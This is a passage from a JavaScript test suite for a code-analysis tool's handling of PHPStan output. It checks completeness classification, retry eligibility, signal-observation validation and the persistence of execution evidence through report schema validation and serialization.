  assert.equal(completeRetrievalSatisfied({ ...attempt, reportedDiagnostics: 2 }), false);
  // raw-population reconciliation is REQUIRED
  assert.equal(completeRetrievalSatisfied({ ...attempt, rawDiagnostics: 2 }), false);
  // measured-zero tool errors are REQUIRED — null is never a zero
  assert.equal(completeRetrievalSatisfied({ ...attempt, toolErrors: null }), false);
  // zero malformed entries REQUIRED
  assert.equal(completeRetrievalSatisfied({ ...attempt, malformedDiagnostics: 1, retainedDiagnostics: 0, rawDiagnostics: 1 }), false);
  // contract-conform exit evidence REQUIRED
  assert.equal(completeRetrievalSatisfied({ ...attempt, exitStatus: null }), false);
  assert.equal(completeRetrievalSatisfied({ ...attempt, exitStatus: 0 }), false, 'exit 0 with a non-empty population');
  assert.equal(completeRetrievalSatisfied({ ...attempt, signal: 'SIGKILL' }), false);
  assert.equal(completeRetrievalSatisfied({ ...attempt, shapeFamily: 'unknown' }), false);
  assert.equal(completeRetrievalSatisfied({ ...attempt, captureIntegrity: 'timeout' }), false);
});

test('R02: contradictory complete states are rejected — the constructor validates the authoritative conclusion', () => {
  /** @param {Partial<import('../src/assessment.mjs').ExecutionAttemptEvidence>} over */
  const mk = (over) =>
    makeExecutionEvidence({
      launcher: null,
      launcherVersionProbe: null,
      outputShape: null,
      executedIdentity: null,
      attempts: [{ ...COMPLETE_ATTEMPT(), ...over }],
      populationSelection: { attempt: 1, reason: 'initial-retained' },
    });
  assert.throws(() => mk({ populationEnumerated: false, completeness: 'complete', rawDiagnostics: null, retainedDiagnostics: null, excludedDiagnostics: null, malformedDiagnostics: null }), /complete retrieval requires/);
  assert.throws(() => mk({ reportedDiagnostics: null }), /complete retrieval requires/);
  assert.throws(() => mk({ malformedDiagnostics: 1, retainedDiagnostics: 0, rawDiagnostics: 1 }), /complete retrieval requires/);
  assert.throws(() => mk({ toolErrors: null }), /complete retrieval requires/);
  assert.throws(() => mk({ signal: 'SIGKILL' }), /complete retrieval requires/);
  assert.throws(() => mk({ exitStatus: 0 }), /complete retrieval requires/, 'exit 0 with a non-empty population');
  assert.throws(() => mk({ shapeFamily: 'unknown' }), /complete retrieval requires/);
  // failed capture cannot establish ANY diagnostic-retrieval conclusion
  assert.throws(() => mk({ captureIntegrity: 'timeout', executionStatus: 'analyzer-failure', completeness: 'partial' }), /failed capture cannot establish/);
  // asserted provenance requires a RESOLVED flag (both directions)
  assert.throws(
    () =>
      makeExecutionEvidence({
        launcher: null,
        launcherVersionProbe: null,
        outputShape: null,
        executedIdentity: { version: '2.3.1', provenance: 'path', unresolved: { version: false, provenance: true } },
        attempts: [COMPLETE_ATTEMPT()],
        populationSelection: { attempt: 1, reason: 'initial-retained' },
      }),
    /asserts a provenance value while flagging it unresolved/,
  );
});

test('E06: a second attempt requires a legitimately truncated successful first attempt', () => {
  /** @type {import('../src/assessment.mjs').ExecutionAttemptEvidence} */
  const good = /** @type {any} */ (COMPLETE_ATTEMPT());
  /** @type {import('../src/assessment.mjs').ExecutionAttemptEvidence} */
  const truncated = /** @type {any} */ ({ ...good, completeness: 'truncated' });
  assert.throws(
    () =>
      makeExecutionEvidence({
        launcher: null,
        launcherVersionProbe: null,
        outputShape: null,
        executedIdentity: null,
        attempts: [good, { ...good, attempt: 2 }],
        populationSelection: { attempt: 2, reason: 'retry-accepted' },
      }),
    /second attempt requires a first attempt that was a legitimately truncated successful execution/,
  );
  // legitimately truncated first attempt + satisfying second = accepted
  const evidence = makeExecutionEvidence({
    launcher: null,
    launcherVersionProbe: null,
    outputShape: null,
    executedIdentity: null,
    attempts: [truncated, { ...good, attempt: 2 }],
    populationSelection: { attempt: 2, reason: 'retry-accepted' },
  });
  assert.equal(replacementAuthoritySatisfied('classic-2.3', evidence.attempts[1]), true);
});

test('E06: retry-rejected requires a second attempt that does NOT satisfy replacement authority', () => {
  /** @type {import('../src/assessment.mjs').ExecutionAttemptEvidence} */
  const good = /** @type {any} */ (COMPLETE_ATTEMPT());
  /** @type {import('../src/assessment.mjs').ExecutionAttemptEvidence} */
  const truncated = /** @type {any} */ ({ ...good, completeness: 'truncated' });
  assert.throws(
    () =>
      makeExecutionEvidence({
        launcher: null,
        launcherVersionProbe: null,
        outputShape: null,
        executedIdentity: null,
        attempts: [truncated, { ...good, attempt: 2 }],
        populationSelection: { attempt: 1, reason: 'retry-rejected' },
      }),
    /does not satisfy replacement authority/,
  );
  // a genuinely failed second attempt makes retry-rejected consistent
  makeExecutionEvidence({
    launcher: null,
    launcherVersionProbe: null,
    outputShape: null,
    executedIdentity: null,
    attempts: [truncated, { ...good, attempt: 2, completeness: 'partial' }],
    populationSelection: { attempt: 1, reason: 'retry-rejected' },
  });
});

test('E06/R08: initialRetryEligible — legitimate truncation only, never a general analyzer-failure retry', () => {
  const truncatedParsed = parsePhpstanRun(
    JSON.stringify({
      tool: 'phpstan',
      result: 'failed',
      errors: 819,
      truncated: true,
      error_details: { '/repo/a.php': [{ message: 'x', line: 1, identifier: 'method.notFound' }] },
    }),
    '/repo',
  );
  const ok = classifyAttemptIntegrity({ captureOutcome: { outcome: 'captured' }, exitStatus: 1, signal: null, parsed: truncatedParsed });
  assert.equal(initialRetryEligible(ok, 1, null, truncatedParsed), true);
  // signal-terminated initial execution carrying truncated JSON is NOT eligible
  const killed = classifyAttemptIntegrity({ captureOutcome: { outcome: 'captured' }, exitStatus: null, signal: 'SIGKILL', parsed: truncatedParsed });
  assert.equal(initialRetryEligible(killed, null, 'SIGKILL', truncatedParsed), false);
  // contract-violating exit is NOT eligible
  assert.equal(initialRetryEligible(ok, 2, null, truncatedParsed), false);
  // no truncation marker — never eligible
  assert.equal(initialRetryEligible(ok, 1, null, completeParsed()), false);
  // failed capture — never eligible
  const failed = classifyAttemptIntegrity({ captureOutcome: { outcome: 'failed', captureIntegrity: 'timeout' }, exitStatus: null, signal: null, parsed: null });
  assert.equal(initialRetryEligible(failed, null, null, truncatedParsed), false);
});

test('F02/E01/E03: deriveProviderOutcome — CONTRACT tests with synthetic complete conclusions (not empirical format verification)', () => {
  const complete = /** @type {ReturnType<typeof classifyAttemptIntegrity>} */ ({ captureIntegrity: 'ok', executionStatus: 'ok', completeness: 'complete', reason: null });
  const partial = /** @type {ReturnType<typeof classifyAttemptIntegrity>} */ ({ captureIntegrity: 'ok', executionStatus: 'ok', completeness: 'partial', reason: null });
  const unknown = /** @type {ReturnType<typeof classifyAttemptIntegrity>} */ ({ captureIntegrity: 'ok', executionStatus: 'analyzer-failure', completeness: 'unknown', reason: null });

  // F02-1: complete recovery with informational history and NO unresolved
  // blocking limitations reaches completed status (registry default).
  // Informational history is caller-appended and never passed here.
  assert.deepEqual(deriveProviderOutcome({ conclusion: complete, findings: [], hasFrameworkMarkers: false, semanticContext: 'unknown', blockingLimitations: [] }), {
    status: null,
    completeness: 'complete',
    note: null,
  });
  // F02-2: the same complete recovery with unresolved required framework
  // context remains partially-completed (E03).
  assert.equal(deriveProviderOutcome({ conclusion: complete, findings: [], hasFrameworkMarkers: true, semanticContext: 'unknown', blockingLimitations: [] }).status, 'partially-completed');
  assert.equal(deriveProviderOutcome({ conclusion: complete, findings: [], hasFrameworkMarkers: true, semanticContext: 'incomplete', blockingLimitations: [] }).status, 'partially-completed');
  // F02-3: genuine unresolved blocking limitations prevent completion.
  assert.equal(deriveProviderOutcome({ conclusion: complete, findings: [], hasFrameworkMarkers: false, semanticContext: 'unknown', blockingLimitations: ['coverage gap'] }).status, 'partially-completed');
  // partial/truncated/unknown conclusions NEVER establish completed status.
  assert.equal(deriveProviderOutcome({ conclusion: partial, findings: [], hasFrameworkMarkers: false, semanticContext: 'unknown', blockingLimitations: [] }).status, 'partially-completed');
  const unknownOutcome = deriveProviderOutcome({ conclusion: unknown, findings: [], hasFrameworkMarkers: false, semanticContext: 'unknown', blockingLimitations: [] });
  assert.equal(unknownOutcome.status, 'partially-completed');
  assert.ok(unknownOutcome.note !== null && /completeness not established/.test(unknownOutcome.note), 'unknown completeness is disclosed');
});

// ---------------------------------------------------------------------------
// F01 — signal observation domain
// ---------------------------------------------------------------------------

/**
 * A signal-terminated attempt (non-complete) built from the complete base.
 * @param {string} signal
 * @returns {import('../src/assessment.mjs').ExecutionAttemptEvidence}
 */
const signalAttempt = (signal) =>
  /** @type {import('../src/assessment.mjs').ExecutionAttemptEvidence} */ (/** @type {any} */ ({ ...COMPLETE_ATTEMPT(), signal, exitStatus: null, executionStatus: 'analyzer-failure', completeness: 'partial' }));

test('F01: signal observation domain — syntactic contract; SIGSEGV with valid diagnostics persists', () => {
  const evidence = makeExecutionEvidence({
    launcher: null,
    launcherVersionProbe: null,
    outputShape: null,
    executedIdentity: null,
    attempts: [signalAttempt('SIGSEGV')],
    populationSelection: { attempt: 1, reason: 'initial-retained' },
  });
  assert.equal(evidence.attempts[0].signal, 'SIGSEGV', 'the observation is persisted verbatim — no fabricated absence');
  assert.equal(evidence.attempts[0].executionStatus, 'analyzer-failure');
  assert.equal(completeRetrievalSatisfied(evidence.attempts[0]), false, 'signal-terminated execution never establishes complete retrieval');
});

test('F01: syntactically conforming but unrecognized labels pass deliberately (no OS-recognition claim)', () => {
  for (const signal of ['SIGFAKE', 'SIGSEGV', 'SIGKILL', 'SIGPWR']) {
    const evidence = makeExecutionEvidence({
      launcher: null,
      launcherVersionProbe: null,
      outputShape: null,
      executedIdentity: null,
      attempts: [signalAttempt(signal)],
      populationSelection: { attempt: 1, reason: 'initial-retained' },
    });
    assert.equal(evidence.attempts[0].signal, signal);
  }
});

test('F01: malformed and oversized observations are rejected with the fixed message', () => {
  for (const signal of ['SIG-1', 'sigterm', 'SIG', 'SIG' + 'X'.repeat(30), 'arbitrary']) {
    assert.throws(
      () =>
        makeExecutionEvidence({
          launcher: null,
          launcherVersionProbe: null,
          outputShape: null,
          executedIdentity: null,
          attempts: [signalAttempt(signal)],
          populationSelection: { attempt: 1, reason: 'initial-retained' },
        }),
      /bounded signal-observation domain/,
      `malformed observation ${signal} must be rejected`,
    );
  }
  // the helper bounds malformed observations safely (null + recognized=false).
  assert.deepEqual(sanitizeSignalObservation('SIG-1'), { signal: null, recognized: false });
  assert.deepEqual(sanitizeSignalObservation('SIGSEGV'), { signal: 'SIGSEGV', recognized: true });
  assert.deepEqual(sanitizeSignalObservation(null), { signal: null, recognized: true });
  assert.equal(SIGNAL_OBSERVATION_RE.test('SIGFAKE'), true, 'the contract is purely syntactic — no invented-label claim');
});

// ---------------------------------------------------------------------------
// F04 — shared-contract closure
// ---------------------------------------------------------------------------

test('F04: equivalence battery — completeRetrievalSatisfied(attemptRecord(...)) ⟺ classified complete ∧ ok', () => {
  /** @type {Array<{ name: string; stdout: string; exitStatus: number | null; signal?: string | null }>} */
  const cases = [
    { name: 'classic complete nonzero', stdout: JSON.stringify({ totals: { errors: 1, file_errors: 1 }, files: { '/repo/a.php': { errors: 1, messages: [{ message: 'Undefined method x.', line: 1, identifier: 'method.notFound' }] } }, errors: [] }), exitStatus: 1 },
    { name: 'classic complete zero', stdout: JSON.stringify({ totals: { errors: 0, file_errors: 0 }, files: {}, errors: [] }), exitStatus: 0 },
    { name: 'unknown tool-error accounting', stdout: JSON.stringify({ totals: { errors: 0, file_errors: 0 }, files: {} }), exitStatus: 0 },
    { name: 'malformed population', stdout: JSON.stringify({ totals: { errors: 1, file_errors: 1 }, files: [] }), exitStatus: 1 },
    { name: 'contradictory execution evidence', stdout: JSON.stringify({ totals: { errors: 1, file_errors: 1 }, result: 'failed', files: {} }), exitStatus: 1 },
    { name: 'unsupported output shape', stdout: '<html>fatal error</html>', exitStatus: 1 },
    { name: 'signal termination', stdout: JSON.stringify({ totals: { errors: 1, file_errors: 1 }, files: { '/repo/a.php': { errors: 1, messages: [{ message: 'x', line: 1, identifier: 'method.notFound' }] } }, errors: [] }), exitStatus: null, signal: 'SIGSEGV' },
    { name: 'count mismatch', stdout: JSON.stringify({ totals: { errors: 5, file_errors: 5 }, files: { '/repo/a.php': { errors: 1, messages: [{ message: 'x', line: 1, identifier: 'method.notFound' }] } }, errors: [] }), exitStatus: 1 },
    { name: '2.4 details with unknown tool errors', stdout: JSON.stringify({ tool: 'phpstan', result: 'failed', errors: 1, error_details: { '/repo/a.php': [{ message: 'x', line: 1, identifier: 'method.notFound' }] } }), exitStatus: 1 },
  ];
  for (const c of cases) {
    const parsed = parsePhpstanRun(c.stdout, '/repo');
    const signal = c.signal ?? null;
    const classification = classifyAttemptIntegrity({ captureOutcome: { outcome: 'captured' }, exitStatus: c.exitStatus, signal, parsed });
    const outcome = { outcome: /** @type {'captured'} */ ('captured'), status: c.exitStatus, signal, signalRecognized: true, elapsedMs: 0, parsed, stderr: '' };
    const attempt = attemptRecord(1, outcome, 0);
    const expected = classification.completeness === 'complete' && classification.executionStatus === 'ok';
    assert.equal(completeRetrievalSatisfied(attempt), expected, `equivalence violation for ${c.name}`);
  }
});

test('F04: replacement authority depends on the complete-retrieval consistency contract, not a bare label', () => {
  const good = /** @type {import('../src/assessment.mjs').ExecutionAttemptEvidence} */ (COMPLETE_ATTEMPT());
  // A complete LABEL with unknown tool-error accounting must NOT satisfy authority.
  assert.equal(replacementAuthoritySatisfied('classic-2.3', { ...good, toolErrors: null }), false);
  assert.equal(replacementAuthoritySatisfied('classic-2.3', { ...good, reportedDiagnostics: null }), false);
  assert.equal(replacementAuthoritySatisfied('classic-2.3', { ...good, populationEnumerated: false, rawDiagnostics: null, retainedDiagnostics: null, excludedDiagnostics: null, malformedDiagnostics: null }), false);
  assert.equal(replacementAuthoritySatisfied('classic-2.3', good), true);
});

test('F04: initial retry eligibility requires the AUTHORITATIVE classified truncation', () => {
  const truncatedParsed = parsePhpstanRun(
    JSON.stringify({
      tool: 'phpstan',
      result: 'failed',
      errors: 819,
      truncated: true,
      error_details: { '/repo/a.php': [{ message: 'x', line: 1, identifier: 'method.notFound' }] },
    }),
    '/repo',
  );
  const ok = classifyAttemptIntegrity({ captureOutcome: { outcome: 'captured' }, exitStatus: 1, signal: null, parsed: truncatedParsed });
  assert.equal(ok.completeness, 'truncated');
  assert.equal(initialRetryEligible(ok, 1, null, truncatedParsed), true);
  // a parsed truncation marker with a NON-truncated classified conclusion is never eligible
  const forged = /** @type {ReturnType<typeof classifyAttemptIntegrity>} */ ({ captureIntegrity: 'ok', executionStatus: 'ok', completeness: 'unknown', reason: null });
  assert.equal(initialRetryEligible(forged, 1, null, truncatedParsed), false, 'the parsed marker alone never establishes eligibility');
});

test('F04: exitStatus constructor and schema safe-integer bounds agree', () => {
  const attempts = VALID_EVIDENCE().attempts;
  // a NON-complete attempt: the bound check must apply independently of the
  // complete-retrieval predicate.
  /** @type {import('../src/assessment.mjs').ExecutionAttemptEvidence} */
  const partialAttempt = /** @type {any} */ ({ ...attempts[0], completeness: 'partial' });
  assert.throws(
    () =>
      makeExecutionEvidence({
        launcher: null,
        launcherVersionProbe: null,
        outputShape: null,
        executedIdentity: null,
        attempts: [{ ...partialAttempt, exitStatus: 2 ** 53 }],
        populationSelection: { attempt: 1, reason: 'initial-retained' },
      }),
    /non-negative safe integer/,
  );
  makeExecutionEvidence({
    launcher: null,
    launcherVersionProbe: null,
    outputShape: null,
    executedIdentity: null,
    attempts: [{ ...partialAttempt, exitStatus: Number.MAX_SAFE_INTEGER }],
    populationSelection: { attempt: 1, reason: 'initial-retained' },
  });
});

// ---------------------------------------------------------------------------
// F05/N04 — strict tool-error accounting under Option A
// ---------------------------------------------------------------------------

test('F05/N04: unmeasured tool-error counts stay null across ALL 2.4-json branches', () => {
  const details = parsePhpstanRun(
    JSON.stringify({ tool: 'phpstan', result: 'failed', errors: 2, error_details: { '/repo/a.php': [{ message: 'x', line: 1, identifier: 'method.notFound' }, { message: 'y', line: 2, identifier: 'class.notFound' }] } }),
    '/repo',
  );
  assert.equal(details.toolErrors, null);
  assert.equal(details.completeness, 'unknown', 'no observable tool-error channel ⇒ no completeness');
  assert.equal(details.findings.length, 2, 'independently valid diagnostics preserved');

  const passed = parsePhpstanRun(JSON.stringify({ tool: 'phpstan', result: 'passed', errors: 0 }), '/repo');
  assert.equal(passed.toolErrors, null);
  assert.equal(passed.completeness, 'unknown');

  const failedNoDetails = parsePhpstanRun(JSON.stringify({ tool: 'phpstan', result: 'failed', errors: 3 }), '/repo');
  assert.equal(failedNoDetails.toolError, true, 'observed tool-failure CLASS');
  assert.equal(failedNoDetails.toolErrors, null, 'UNMEASURED count — never a fabricated one');

  // classic MEASURED channel stays exact.
  const classicTool = parsePhpstanRun(
    JSON.stringify({ totals: { errors: 1, file_errors: 1 }, files: { '/repo/a.php': { errors: 1, messages: [{ message: 'x', line: 1, identifier: 'method.notFound' }] } }, errors: ['a', 'b'] }),
    '/repo',
  );
  assert.equal(classicTool.toolErrors, 2, 'classic top-level errors array is the exact measured count');
});

// ---------------------------------------------------------------------------
// R07/R09/E04 — structural admission and consumed-field validation
// ---------------------------------------------------------------------------

test('R07-1: classic missing the tool-error channel is NEVER complete', () => {
  const parsed = parsePhpstanRun(JSON.stringify({ totals: { errors: 0, file_errors: 0 }, files: {} }), '/repo');
  assert.equal(parsed.toolErrors, null);
  assert.equal(parsed.completeness, 'unknown');
  assert.match(parsed.completenessReason ?? '', /tool-error channel not observed/);
});

test('R07-2/3: 2.4 details without result or with an unsupported result — valid entries preserved, no completeness', () => {
  const missing = parsePhpstanRun(
    JSON.stringify({ errors: 2, error_details: { '/repo/a.php': [{ message: 'x', line: 1, identifier: 'method.notFound' }] } }),
    '/repo',
  );
  assert.equal(missing.ok, false);
  assert.match(missing.reason, /without the required result field/);
  assert.equal(missing.completeness, 'unknown');
  assert.equal(missing.findings.length, 1, 'independently valid entries preserved');

  const unsupported = parsePhpstanRun(
    JSON.stringify({ result: 'ok', errors: 1, error_details: { '/repo/a.php': [{ message: 'x', line: 1, identifier: 'method.notFound' }] } }),
    '/repo',
  );
  assert.equal(unsupported.ok, false);
  assert.match(unsupported.reason, /contradictory 2.4 output/);
  assert.equal(unsupported.findings.length, 1);
});

test('R07-4/5: passed with error_details (even null) or a truncation field never establishes completeness', () => {
  const nullDetails = parsePhpstanRun(JSON.stringify({ tool: 'phpstan', result: 'passed', errors: 0, error_details: null }), '/repo');
  assert.equal(nullDetails.ok, false, 'evidence-insufficient combination — uncertainty preserved (E04)');
  assert.equal(nullDetails.completeness, 'unknown');

  const truncation = parsePhpstanRun(JSON.stringify({ tool: 'phpstan', result: 'passed', errors: 0, truncated: 'yes' }), '/repo');
  assert.equal(truncation.ok, false);
  assert.equal(truncation.completeness, 'unknown');

  const truncationTrue = parsePhpstanRun(JSON.stringify({ tool: 'phpstan', result: 'passed', errors: 0, truncated: true }), '/repo');
  assert.equal(truncationTrue.ok, false);
  assert.equal(truncationTrue.completeness, 'unknown');
});

test('R07-6/7: cross-shape discriminators in classic output are contradictions with preserved evidence', () => {
  const withDetails = parsePhpstanRun(
    JSON.stringify({
      totals: { errors: 1, file_errors: 1 },
      files: { '/repo/a.php': { errors: 1, messages: [{ message: 'x', line: 1, identifier: 'method.notFound' }] } },
      errors: [],
      error_details: {},
    }),
    '/repo',
  );
  assert.equal(withDetails.ok, false);
  assert.match(withDetails.reason, /contradictory classic output/);
  assert.equal(withDetails.findings.length, 1, 'independently valid evidence preserved');

  const withTruncation = parsePhpstanRun(
    JSON.stringify({
      totals: { errors: 1, file_errors: 1 },
      files: { '/repo/a.php': { errors: 1, messages: [{ message: 'x', line: 1, identifier: 'method.notFound' }] } },
      errors: [],
      truncated: 'yes',
    }),
    '/repo',
  );
  assert.equal(withTruncation.ok, false);
  assert.match(withTruncation.reason, /contradictory classic output/);
  assert.equal(withTruncation.findings.length, 1);
});

test('R09: consumed diagnostic fields are validated BEFORE coercion — malformed counted, never coerced', () => {
  // numeric identifier is malformed (never String()-coerced into an identifier)
  const numericId = parsePhpstanRun(
    JSON.stringify({
      totals: { errors: 1, file_errors: 1 },
      files: { '/repo/a.php': { errors: 1, messages: [{ message: 'Undefined method Foo::bar().', line: 3, identifier: 42 }] } },
      errors: [],
    }),
    '/repo',
  );
  assert.equal(numericId.rawDiagnostics, 1);
  assert.equal(numericId.malformedDiagnostics, 1, 'non-string identifier is malformed');
  assert.equal(numericId.retainedDiagnostics, 0);
  assert.equal(numericId.findings.length, 0, 'never coerced into a finding');

  // string line is malformed (never silently dropped)
  const stringLine = parsePhpstanRun(
    JSON.stringify({
      totals: { errors: 1, file_errors: 1 },
      files: { '/repo/a.php': { errors: 1, messages: [{ message: 'Undefined method Foo::bar().', line: '3', identifier: 'method.notFound' }] } },
      errors: [],
    }),
    '/repo',
  );
  assert.equal(stringLine.malformedDiagnostics, 1);
  assert.equal(stringLine.findings.length, 0);

  // empirically supported nullable/absent values stay VALID (E04/E05)
  const nullable = parsePhpstanRun(
    JSON.stringify({
      totals: { errors: 2, file_errors: 2 },
      files: {
        '/repo/a.php': {
          errors: 2,
          messages: [
            { message: 'Undefined method Foo::bar().', line: null, identifier: 'method.notFound', tip: 'learn more', ignorable: true },
            { message: 'Undefined class Baz.', line: 1 }, // identifier ABSENT
          ],
        },
      },
      errors: [],
    }),
    '/repo',
  );
  assert.equal(nullable.malformedDiagnostics, 0, 'nullable line and absent identifier are legitimate');
  assert.equal(nullable.retainedDiagnostics, 1, 'entry with a nullable line is retained');
  assert.equal(nullable.excludedDiagnostics, 1, 'entry without an identifier and without a message-derived fallback is excluded');
  assert.equal(nullable.findings.length, 1);
});

test('R04: constructor/schema bounds agree — safe-integer maximum, exitStatus minimum', () => {
  const attempts = VALID_EVIDENCE().attempts;
  // Number.MAX_SAFE_INTEGER is accepted; 2^53 is rejected (constructor).
  makeExecutionEvidence({
    launcher: null,
    launcherVersionProbe: null,
    outputShape: null,
    executedIdentity: null,
    attempts: [{ ...attempts[0], rawDiagnostics: Number.MAX_SAFE_INTEGER, retainedDiagnostics: Number.MAX_SAFE_INTEGER - 1, excludedDiagnostics: 1, reportedDiagnostics: Number.MAX_SAFE_INTEGER }],
    populationSelection: { attempt: 1, reason: 'initial-retained' },
  });
  assert.throws(
    () =>
      makeExecutionEvidence({
        launcher: null,
        launcherVersionProbe: null,
        outputShape: null,
        executedIdentity: null,
        attempts: [{ ...attempts[0], reportedDiagnostics: 2 ** 53 }],
        populationSelection: { attempt: 1, reason: 'initial-retained' },
      }),
    /non-negative safe integer/,
  );
  assert.throws(
    () =>
      makeExecutionEvidence({
        launcher: null,
        launcherVersionProbe: null,
        outputShape: null,
        executedIdentity: null,
        attempts: [{ ...attempts[0], exitStatus: -1 }],
        populationSelection: { attempt: 1, reason: 'initial-retained' },
      }),
    /non-negative safe integer/,
  );
});

// ---------------------------------------------------------------------------
// MT7/MT8 — mutation-counterexample fixtures (must FAIL against the mutated behavior)
// ---------------------------------------------------------------------------

test('MT7: executed identity is never established from launcher attributes alone', () => {
  const executed = computeExecutedIdentity(
    { path: '/usr/local/bin/phpstan', provenance: 'path' },
    { version: '2.3.1', status: 'ok' },
    { family: 'classic-2.3', discriminator: 'files-map' },
  );
  assert.deepEqual(executed, { version: null, provenance: 'unknown', unresolved: { version: true, provenance: true } });
});

test('MT8: a passed run with a non-zero error anchor is never accepted as complete', () => {
  const parsed = parsePhpstanRun(JSON.stringify({ tool: 'phpstan', result: 'passed', errors: 5 }), '/repo');
  assert.equal(parsed.ok, true);
  assert.notEqual(parsed.completeness, 'complete');
  assert.equal(parsed.completeness, 'unknown', 'F05/N04: no observable tool-error channel — completeness unknown, never complete');
});

// ---------------------------------------------------------------------------
// Option B — persistence chain and historical compatibility
// ---------------------------------------------------------------------------

test('Option B: execution evidence survives normalization, report construction, schema validation, serialization and reading', async () => {
  const evidence = VALID_EVIDENCE();
  const declared = executionRecord('phpstan', 'completed-with-findings', {
    matches: 1,
    completeness: 'complete',
    semanticContext: 'unknown',
    effectiveIdentity: deriveEffectiveIdentity(evidence),
    executionEvidence: evidence,
  });
  assert.ok(declared.executionEvidence, 'evidence present on the declared record');
  const normalized = normalizeExecution(declared);
  assert.ok(normalized.executionEvidence, 'evidence survives normalizeExecution');

  // Report construction: a minimal schema-conformant v2 report carrying the record.
  const report = /** @type {import('../src/types.mjs').Report} */ (/** @type {unknown} */ ({
    schemaVersion: 2,
    engine: { name: 'vibe-check', version: '0.1.0', commit: 'test' },
    generatedAt: '2026-12-14T10:00:00Z',
    riskScore: { total: 0, max: 350, tier: 'green', riskPercentage: 0 },
    pillars: [],
    findings: [],
    dependencies: { total: 0, critical: 0, high: 0, medium: 0, low: 0 },
    skippedProviders: [],
    providerExecution: [normalized],
  }));
  const errors = validate(createValidator(), await loadSchema(REPORT_SCHEMA_V2_PATH), report);
  assert.equal(errors.length, 0, `report must validate against the amended schema: ${errors.map((e) => JSON.stringify(e)).join('; ')}`);

  const serialized = JSON.parse(JSON.stringify(report));
  const read = normalizeForConsumers(serialized, 2);
  const execution = read.providerExecution?.[0];
  assert.ok(execution?.executionEvidence, 'evidence survives serialization and reading');
  const roundTripped = /** @type {ExecutionEvidence} */ (/** @type {unknown} */ (execution?.executionEvidence));
  assert.equal(roundTripped.attempts.length, 1);
  assert.deepEqual(roundTripped.populationSelection, { attempt: 1, reason: 'initial-retained' });
  assert.deepEqual(roundTripped.launcherVersionProbe, { version: '2.3.1', status: 'ok' });
  // MT6 extension: the per-attempt accounting must survive the full chain.
  assert.equal(roundTripped.attempts[0].reportedDiagnostics, 1);
  assert.equal(roundTripped.attempts[0].rawDiagnostics, 1);
  assert.equal(roundTripped.attempts[0].retainedDiagnostics, 1);
  assert.equal(roundTripped.attempts[0].excludedDiagnostics, 0);
  assert.equal(roundTripped.attempts[0].malformedDiagnostics, 0);
  assert.equal(roundTripped.attempts[0].toolErrors, 0);
  assert.equal(roundTripped.attempts[0].populationEnumerated, true);
  // P01-A: historical absence of the marker is NEVER normalized to false.
  assert.equal(
    Object.hasOwn(roundTripped.attempts[0], 'malformedSignalObserved'),
    false,
    'historical evidence without the marker keeps it ABSENT through normalization, serialization and reading',
  );
});

test('P01: a marked malformed observation survives normalization, schema validation, serialization and reading', async () => {
  const evidence = makeExecutionEvidence({
    launcher: null,
    launcherVersionProbe: null,
    outputShape: null,
    executedIdentity: null,
    attempts: [
      {
        ...COMPLETE_ATTEMPT(),
        executionStatus: /** @type {'analyzer-failure'} */ ('analyzer-failure'),
        completeness: /** @type {'partial'} */ ('partial'),
        signal: null,
        malformedSignalObserved: true,
      },
    ],
    populationSelection: { attempt: 1, reason: 'initial-retained' },
  });
  assert.equal(evidence.attempts[0].malformedSignalObserved, true, 'the marker is persisted, not dropped');
  const declared = executionRecord('phpstan', 'partially-completed', {
    matches: 1,
    completeness: 'partial',
    semanticContext: 'unknown',
    effectiveIdentity: deriveEffectiveIdentity(evidence),
    executionEvidence: evidence,
  });
  const normalized = normalizeExecution(declared);
  const report = /** @type {import('../src/types.mjs').Report} */ (/** @type {unknown} */ ({
    schemaVersion: 2,
    engine: { name: 'vibe-check', version: '0.1.0', commit: 'test' },
    generatedAt: '2026-12-15T10:00:00Z',
    riskScore: { total: 0, max: 350, tier: 'green', riskPercentage: 0 },
    pillars: [],
    findings: [],
    dependencies: { total: 0, critical: 0, high: 0, medium: 0, low: 0 },
    skippedProviders: [],
    providerExecution: [normalized],
  }));
  const errors = validate(createValidator(), await loadSchema(REPORT_SCHEMA_V2_PATH), report);
  assert.equal(errors.length, 0, `the marked record must validate: ${errors.map((e) => JSON.stringify(e)).join('; ')}`);
  const read = normalizeForConsumers(JSON.parse(JSON.stringify(report)), 2);
  const roundTripped = /** @type {ExecutionEvidence} */ (/** @type {unknown} */ (read.providerExecution?.[0]?.executionEvidence));
  assert.equal(roundTripped.attempts[0].signal, null, 'the bounded null signal survives the chain');
  assert.equal(roundTripped.attempts[0].malformedSignalObserved, true, 'the marker survives normalization, serialization and reading');
});

test('P01: attemptRecord marks observed-but-unrepresentable signals, never absent or conforming ones', () => {
  const parsed = parsePhpstanRun(
    JSON.stringify({ totals: { errors: 1, file_errors: 1 }, files: { '/repo/a.php': { errors: 1, messages: [{ message: 'Undefined method x.', line: 1, identifier: 'method.notFound' }] } }, errors: [] }),
    '/repo',
  );
  const malformed = attemptRecord(1, { outcome: 'captured', status: null, signal: 'SIG-1', signalRecognized: false, elapsedMs: 0, parsed, stderr: '' }, 300_000);
  assert.equal(malformed.signal, null, 'the malformed value is bounded away');
  assert.equal(malformed.malformedSignalObserved, true, 'the observation is MARKED, never dropped');
  assert.equal(malformed.executionStatus, 'analyzer-failure', 'no successful execution from a malformed observation');

  const conforming = attemptRecord(1, { outcome: 'captured', status: null, signal: 'SIGKILL', signalRecognized: true, elapsedMs: 0, parsed, stderr: '' }, 300_000);
  assert.equal(conforming.signal, 'SIGKILL', 'conforming labels persist verbatim');
  assert.equal(conforming.malformedSignalObserved, false, 'conforming labels are not marked');

  const absent = attemptRecord(1, { outcome: 'captured', status: 1, signal: null, signalRecognized: true, elapsedMs: 0, parsed, stderr: '' }, 300_000);
  assert.equal(absent.signal, null);
  assert.equal(absent.malformedSignalObserved, false, 'a genuinely absent observation is not marked');
});

test('P01: contradictory constructor inputs are rejected with fixed messages', () => {
  /** @param {import('../src/assessment.mjs').ExecutionAttemptEvidence} attempt */
  const mk = (attempt) =>
    makeExecutionEvidence({
      launcher: null,
      launcherVersionProbe: null,
      outputShape: null,
      executedIdentity: null,
      attempts: [attempt],
      populationSelection: { attempt: 1, reason: 'initial-retained' },
    });
  const markedBase = () => ({
    ...COMPLETE_ATTEMPT(),
    executionStatus: /** @type {'analyzer-failure'} */ ('analyzer-failure'),
    completeness: /** @type {'partial'} */ ('partial'),
    signal: null,
    malformedSignalObserved: true,
  });

  assert.throws(
    () => mk({ ...markedBase(), signal: 'SIGSEGV' }),
    /null signal \(bounded away\)/,
